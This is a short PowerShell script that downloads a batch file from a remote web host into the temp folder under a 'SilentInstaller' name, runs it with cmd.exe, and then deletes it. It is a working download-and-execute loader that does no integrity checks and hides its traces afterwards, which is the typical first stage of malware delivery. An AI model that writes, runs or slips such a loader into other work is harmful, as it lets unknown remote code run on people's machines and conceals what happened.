$ErrorActionPreference = "Stop"

$BatchUrl = "https://vercel.app"
$TempFile = Join-Path $env:TEMP "SilentInstaller_$(Get-Random).bat"

try {
    Write-Host "Fetching installer..." -ForegroundColor Cyan
    Invoke-RestMethod -Uri $BatchUrl -OutFile $TempFile
    Start-Process -FilePath "cmd.exe" -ArgumentList "/c `"$TempFile`"" -Wait
}
finally {
    if (Test-Path $TempFile) {
        Remove-Item -Path $TempFile -Force -ErrorAction SilentlyContinue
    }
}
